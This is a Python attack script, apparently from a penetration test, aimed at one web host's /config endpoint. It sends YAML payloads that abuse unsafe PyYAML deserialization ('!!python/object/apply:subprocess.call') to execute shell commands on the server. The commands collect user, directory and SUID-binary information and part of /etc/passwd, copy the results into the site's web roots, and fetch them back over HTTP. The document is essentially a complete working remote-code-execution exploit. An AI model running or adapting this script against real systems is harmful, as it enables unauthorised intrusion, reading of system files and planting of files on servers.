import json, urllib.request, traceback

BASE='https://e144b6e1-6cb8-43e4-a1eb-527ca522abe4.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+'='+ (v if isinstance(v,str) else json.dumps(v)))
def raw(method, path, data=None, ctype='application/x-yaml'):
    h={'User-Agent':UA}
    if data is not None and isinstance(data,str): data=data.encode()
    if data is not None and ctype: h['Content-Type']=ctype
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=40) as resp:
            return resp.status, dict(resp.headers), resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode('utf-8','replace')[:1500]
    except Exception as e:
        return -1, {}, 'ERR '+repr(e)
def yaml_post(y):
    s,h,b=raw('POST','/config', y)
    return f"{s} {b[:500]!r}"
try:
    # 1. test exception echo
    log('EXC_ECHO', yaml_post('!!python/object/apply:builtins.Exception ["PTMARKER"]\n'))
    # 2. test dict reflection
    log('DICT_REFL', yaml_post('status: PTMARKER\nwarning: PTMARKER2\nconfig_type: PTMARKER3\n'))
    # 3. recon: dump system info to candidate webroots
    recon_cmd = "(id; echo ---; pwd; echo ---; ls -la /app; echo ---; ls -la /app/* 2>/dev/null | head -60; echo ---; find / -perm -4000 -type f 2>/dev/null; echo ---; head -30 /etc/passwd) > /tmp/recon.txt 2>&1; for d in /app/frontend/dist /app/frontend/dist/assets /app/static /app/dist /app/frontend/public /app/backend/static /var/www/html /usr/share/nginx/html /app /tmp; do cp /tmp/recon.txt $d/pt-rec.txt 2>/dev/null; done"
    y = '!!python/object/apply:subprocess.call [["sh","-c",'+json.dumps(recon_cmd)+']]\n'
    log('RECON_WRITE', yaml_post(y))
    # 4. try to read it back from candidate URL paths
    for p in ['/pt-rec.txt','/assets/pt-rec.txt','/static/pt-rec.txt']:
        s,h,b=raw('GET',p,ctype=None)
        marker = 'NOTSPA' if 'PyTraix' not in b[:300] else 'SPA'
        log('GETBACK '+p, f"{s} {marker} body={b[:2500]!r}")
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('pt-recon.txt','w').write('\n\n'.join(out))
